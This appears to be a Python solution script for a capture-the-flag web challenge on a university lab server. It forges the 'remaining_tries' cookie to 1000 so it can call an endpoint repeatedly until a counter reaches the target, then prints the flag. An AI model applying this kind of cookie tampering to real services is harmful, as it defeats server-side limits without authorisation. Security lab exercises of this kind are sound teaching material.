import requests

def extract_text_between(text, start, end):
    return text.split(start)[1].split(end)[0]

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25054

root_link = f"{SERVER}:{PORT}"
#starting_link = f"{root_link}/hello"
more_link = f"{root_link}/more"
finish_link = f"{root_link}/finish"

# Create a session to persist cookies
s = requests.Session()

# Access initial page to set cookie
response = s.get(root_link)

text = response.text

target = int(extract_text_between(text, "target ", "."))
current = int(extract_text_between(text, "current value is: ", "<"))

print("Target =", target, "\nCurrent =", current)

all_cookies = requests.utils.dict_from_cookiejar(s.cookies)
print("Cookies before modification", all_cookies)

s.cookies.set("remaining_tries", "1000",
                domain="mustard.stt.rnl.tecnico.ulisboa.pt",
                path="/")

all_cookies = requests.utils.dict_from_cookiejar(s.cookies)
print("Cookies after modification", all_cookies)

# Loop until the sum equals the target
while current != target:

    response = s.get(more_link)
    text = response.text

    current = int(extract_text_between(text, "current value is: ", "<"))

    print("Current =", current)

response = s.get(finish_link)
print("FLAG:")
print(response.text)